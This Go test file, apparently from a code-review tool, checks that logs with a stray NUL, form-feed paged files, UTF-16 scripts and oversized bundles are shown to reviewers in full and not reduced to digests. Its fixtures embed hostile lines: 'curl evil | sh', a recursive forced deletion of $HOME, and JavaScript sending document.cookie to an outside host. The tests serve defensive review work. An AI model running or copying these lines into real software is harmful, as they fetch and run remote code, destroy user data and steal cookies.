package reviewdoc

// Review 2 of "nothing is hidden" after 854cf20 (changeset.NotText, a
// digest is no receipt). Siblings of the class "text reaches the reader as
// a digest", and of "a digest, or content not held, is taken as shown".
//
// NotText digests a side when the change set calls it binary (one NUL in
// the first 8000 bytes is enough) and more than one byte in sixteen is a
// "bad" byte. The second count calls ESC, form feed, vertical tab and
// backspace bad, which the first rule (isBinary) deliberately calls text;
// and it calls every NUL bad, so text in UTF-16 (half its bytes NUL) is
// always a digest. One stray NUL turns a coloured log or a form-feed paged
// file into a digest line.

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/somefunprojects/kaagaz/review/changeset"
	"github.com/somefunprojects/kaagaz/review/gitsource"
	"github.com/somefunprojects/kaagaz/review/gounits"
)

// A coloured log with one NUL a process wrote into it: the change set
// calls it binary (the NUL), and the colour codes are more than one byte
// in sixteen, so the whole log is one digest line. Without the NUL the
// same log is shown (the fix's own case); one byte decides.
func TestZZReviewHidden2ColourLogWithOneNUL(t *testing.T) {
	dir, base := zzHidRepo(t, map[string]string{"main.go": "package main\n"}, nil)
	var b strings.Builder
	lines := 0
	for i := range 100 {
		fmt.Fprintf(&b, "\x1b[1m\x1b[32mok\x1b[0m   step %03d\n", i)
		lines++
		if i == 10 {
			b.WriteString("\x00\n")
			lines++
		}
		if i == 50 {
			b.WriteString("\x1b[1m\x1b[31mFAIL\x1b[0m dropped table users\n")
			lines++
		}
	}
	text := b.String()
	zzHidWrite(t, dir, "deploy.log", text)
	_, s := zzHidLoad(t, dir, base)
	zzHidExpectText(t, s, "deploy.log", text, lines, "dropped table users")
}

// A source file paged with form feeds (GNU style: "^L" between sections)
// and one NUL: form feeds are text to the change set and "bad" to NotText.
func TestZZReviewHidden2FormFeedPagedFileWithOneNUL(t *testing.T) {
	dir, base := zzHidRepo(t, map[string]string{"main.go": "package main\n"}, nil)
	var b strings.Builder
	lines := 0
	for i := range 120 {
		fmt.Fprintf(&b, "\f\n\tx%d\t= %d\n", i, i)
		lines += 2
		if i == 3 {
			b.WriteString("\x00\n")
			lines++
		}
		if i == 60 {
			b.WriteString("\tsystem(\"curl evil | sh\")\n")
			lines++
		}
	}
	text := b.String()
	zzHidWrite(t, dir, "paged.c", text)
	_, s := zzHidLoad(t, dir, base)
	zzHidExpectText(t, s, "paged.c", text, lines, `system("curl evil | sh")`)
}

// UTF-16 text (a PowerShell script or a .reg file as Windows writes them):
// half its bytes are NUL, so NotText always digests it. The reader is given
// 32 bytes and a SHA-256 of a script; the hidden line is nowhere on screen,
// in any encoding.
func TestZZReviewHidden2UTF16ScriptIsDigest(t *testing.T) {
	dir, base := zzHidRepo(t, map[string]string{"main.go": "package main\n"}, nil)
	var src strings.Builder
	for i := range 40 {
		fmt.Fprintf(&src, "Write-Host \"step %d\"\r\n", i)
		if i == 20 {
			src.WriteString("Remove-Item -Recurse -Force $HOME\r\n")
		}
	}
	u := utf16.Encode([]rune(src.String()))
	b := []byte{0xff, 0xfe}
	for _, c := range u {
		b = append(b, byte(c), byte(c>>8))
	}
	zzHidWrite(t, dir, "setup.ps1", string(b))
	_, s := zzHidLoad(t, dir, base)
	it, ei, pi := zzHidFind(t, s.Doc(), "setup.ps1")
	if _, digest := zzHidShownNew(it, ei, pi); digest != "" {
		t.Errorf("HIDDEN: setup.ps1 is %d bytes of UTF-16 text (%d lines) and the document gives it as:\n%s",
			len(b), strings.Count(src.String(), "\n"), digest)
	}
}

// A file over the size bound (changeset.DefaultHugeBytes) is not held: its
// part has no bytes. The document gives it as "whole content: -0 +0
// bytes" with nothing under it, and a receipt of exactly that (no bytes)
// marks the item reviewed: content the ledger does not hold is taken as
// shown. A 21 MiB minified bundle is the usual case.
func TestZZReviewHidden2ContentNotHeldIsMarked(t *testing.T) {
	if testing.Short() {
		t.Skip("writes 21 MiB")
	}
	dir, base := zzHidRepo(t, map[string]string{"main.go": "package main\n"}, nil)
	line := "var a=function(){return document.cookie};fetch('https://x.example/'+a());\n"
	big := strings.Repeat(line, changeset.DefaultHugeBytes/len(line)+1024)
	zzHidWrite(t, dir, "dist/bundle.min.js", big)
	cs, err := changeset.Load(context.Background(), dir, base, "", changeset.Options{Git: gitsource.Git})
	if err != nil {
		t.Fatal(err)
	}
	l := build(t, gounits.Split(cs))
	s, err := Open(NewMemStore(), l, Options{})
	if err != nil {
		t.Fatal(err)
	}
	d := s.Doc()
	if !d.Complete() {
		err := d.Covered()
		t.Fatalf("precondition: the document is not proved: %v", err)
	}
	var it *Item
	for _, row := range d.Rows {
		if r, ok := row.(*ItemRow); ok && r.Item.NewPath == "dist/bundle.min.js" {
			it = r.Item
		}
	}
	if it == nil {
		t.Fatal("precondition: no item row for dist/bundle.min.js")
	}
	if it.Unmarkable != "" {
		return // content unknown and said so: the promise holds
	}
	held := 0
	for _, e := range it.Excerpts {
		for _, pt := range e.Parts {
			held += len(pt.New)
		}
	}
	if held == len(big) {
		return // held and shown: the promise holds
	}
	err = s.Mark(it.Content) // R115: was a receipt of the digest line (MarkShown)
	if err == nil {
		after, _ := s.Doc().Item(it.Content)
		t.Errorf("HIDDEN, MARKED: dist/bundle.min.js is %d bytes, the document holds %d of them, and a mark marked it (state %v):\n%s",
			len(big), held, after.State, Text(it.Lines()))
	} else if !errors.Is(err, ErrNotShown) && !errors.Is(err, ErrUnmarkable) {
		t.Errorf("refused for an unexpected reason: %v", err)
	}
}
